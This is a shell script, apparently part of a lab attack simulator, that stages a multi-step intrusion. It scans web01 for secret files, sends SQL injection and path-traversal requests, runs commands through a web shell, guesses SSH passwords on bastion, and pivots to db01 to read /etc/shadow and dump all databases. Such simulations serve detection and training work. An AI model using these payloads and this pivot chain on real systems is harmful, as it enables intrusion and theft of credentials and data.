#!/bin/sh
# The whole story, in order: scan, exploit, break in, pivot, steal data. Randomised like the others.
STEP_TOTAL=4; . /lab/attacks/lib.sh
use_ip
step "Scanning web01 for hidden files"
for p in $(pick "$(rand 12 18)" .env .git/config admin/ backup.zip config.old db.sql phpmyadmin/ server-status .htpasswd \
          old/ test/ admin.bak dump.sql .DS_Store web.config.bak .svn/entries console/ id_rsa secret.txt staging/); do
    code=$(get "/$p"); sleep 0.$(rand 1 5)
done
say "scanned"
step "Exploiting web01: SQL injection, path traversal, web shell"
hit "/products.php?id=1%27%20OR%20%271%27=%271"
hit "/index.php?page=../../../../etc/passwd"
shell=$(pick 1 uploads/cmd.php uploads/up.php)
for c in $(pick 2 whoami id cat+/etc/hosts uname+-a); do hit "/$shell?cmd=$c"; nap; done
step "Password guessing against bastion (SSH)"
guess bastion deploy root admin
break_in bastion true
step "Pivot to db01, read password hashes, dump the database"
ssh_try bastion "$CREDS_USER" "$CREDS_PASS" \
  "sshpass -p '$CREDS_PASS' ssh $SSHOPT $CREDS_USER@db01 'sudo cat /etc/shadow > /dev/null; sudo /usr/local/bin/mysqldump --all-databases > /tmp/all.sql; echo dumped on \$(hostname)'" \
  && say "db01: /etc/shadow read, database dumped"
done_attack "attack finished"
